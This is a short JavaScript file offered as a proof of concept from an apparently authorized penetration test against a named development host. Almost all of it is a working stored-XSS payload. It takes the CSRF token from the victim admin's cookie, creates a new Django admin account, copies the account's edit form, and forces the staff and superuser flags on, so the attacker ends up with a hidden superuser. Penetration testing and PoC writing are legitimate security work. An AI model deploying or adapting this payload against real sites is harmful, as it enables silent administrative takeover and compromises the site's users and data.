// x.js — Zero-click stored-XSS → superuser chain
// Target: dev.coegi.tech | Authorized pentest PoC (F-2026-24252)

(async () => {
  const csrf = document.cookie.split('csrftoken=')[1].split(';')[0];

  // ── Step 1: Create account ──
  // _continue makes Django redirect to /admin/accounts/customuser/<id>/change/
  const r1 = await fetch('/admin/accounts/customuser/add/', {
    method: 'POST',
    body: new URLSearchParams({
      csrfmiddlewaretoken: csrf,
      username:   'xss_poc_auto',
      email:      'xss_poc_auto@thoropentests.com',
      first_name: 'XSS',
      last_name:  'PoC',
      organization: '',
      _continue:  ''
    })
  });

  // r1.url is the final URL after redirect → contains the new user ID
  const changeUrl = r1.url;
  if (!changeUrl.match(/\/\d+\/change/)) return;   // bail if create failed

  // ── Step 2: Read the change form, harvest every field ──
  // This captures management-form hidden fields (inline formsets),
  // so Django doesn't reject the POST for missing TOTAL_FORMS etc.
  const html = await (await fetch(changeUrl)).text();
  const doc  = new DOMParser().parseFromString(html, 'text/html');
  const data = new URLSearchParams();

  doc.querySelectorAll('form input, form select, form textarea').forEach(el => {
    const n = el.name;
    if (!n || el.type === 'submit') return;
    if (el.type === 'checkbox' || el.type === 'radio') {
      if (el.checked) data.append(n, el.value || 'on');
    } else {
      data.append(n, el.value);
    }
  });

  // ── Step 3: Force elevation flags ──
  data.set('is_active',    'on');
  data.set('is_staff',     'on');
  data.set('is_superuser', 'on');
  data.set('csrfmiddlewaretoken', csrf);
  data.set('_save', '');

  // ── Step 4: Submit → account is now superuser ──
  await fetch(changeUrl, { method: 'POST', body: data });
})();
